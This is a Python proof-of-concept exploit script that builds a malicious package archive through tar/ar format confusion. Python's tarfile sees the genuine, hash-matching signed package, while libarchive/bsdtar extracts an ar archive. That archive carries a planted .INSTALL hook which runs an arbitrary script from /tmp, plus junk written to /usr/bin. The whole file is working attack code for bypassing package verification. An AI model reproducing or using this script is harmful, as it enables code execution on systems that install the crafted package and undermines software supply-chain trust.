# usage: arconf.py <signed .pkg.tar.xz (any package, e.g. alpha-utils)> <out.pkg.tar.xz>
# Format confusion. The first tar header is a v7 header (no "ustar" magic), so libarchive's tar
# bidder scores only 52, while its ar bidder scores 64 for a file starting with "!<arch>\n".
# bsdtar therefore extracts the file as an ar archive. Python's tarfile sees:
#   block 0: a directory whose name is "!<arch>\n#1/19 ...usr/bin/alpha-hello" (exempt from manifest)
#   the genuine package members (all hashes match)
#   a last directory "zz" (v7 header, prefix field empty because byte 345 is NUL)
# libarchive (ar, BSD long names) sees:
#   usr/bin/alpha-hello  = everything up to the last header (junk, copied to /usr/bin)
#   .INSTALL             = evil script, stored at offset 346 of the last tar header
#   junk                 = the rest of the file
import lzma, sys
src, out = sys.argv[1:3]
raw = lzma.decompress(open(src, "rb").read())
end = len(raw.rstrip(b"\0")); end += -end % 512; genuine = raw[:end]

def arh(name, size):
    h = b"%-16s%-12s%-6s%-6s%-8s%-10d`\n" % (name, b"0", b"0", b"0", b"100644", size)
    assert len(h) == 60; return h

def v7dir(block, name_area=None):
    b = bytearray(block)
    if name_area is not None: b[0:len(name_area)] = name_area
    b[100:156] = b"0000755\0" + b"0000000\0" + b"0000000\0" + b"00000000000\0" + b"14000000000\0" + b" " * 8
    b[156:157] = b"5"; b[157] = 0
    b[148:156] = b"%06o\0 " % sum(b)
    return bytes(b)

evil = b"post_install(){ sh /tmp/x;}\n"  # /tmp/x: any script builder writes
F = 512 + len(genuine)                       # offset of the last tar header
h2 = F + 346                                 # offset of ar member 2 (.INSTALL)
d1 = h2 - 68                                 # ar member 1 data size (name + junk)
assert d1 % 2 == 0
blk0 = v7dir(bytearray(512), b"!<arch>\n" + arh(b"#1/19", d1) + b"usr/bin/alpha-hello\0")
last = bytearray(512); last[0:2] = b"zz"; last[345] = 0
m2 = arh(b"#1/8", 8 + len(evil)) + b".INSTALL" + evil
m2 += b"\n" * (len(m2) % 2)
tail_len = 512 + 1024                        # last header + two zero blocks
h3 = 346 + len(m2)
m3 = arh(b"#1/4", tail_len - h3 - 60) + b"junk"
assert h3 + len(m3) <= 512 and (tail_len - h3 - 60) % 2 == 0
last[346:346 + len(m2) + len(m3)] = m2 + m3
data = blk0 + genuine + v7dir(last) + b"\0" * 1024
assert len(data) == F + tail_len
open(out, "wb").write(lzma.compress(data, format=lzma.FORMAT_XZ))
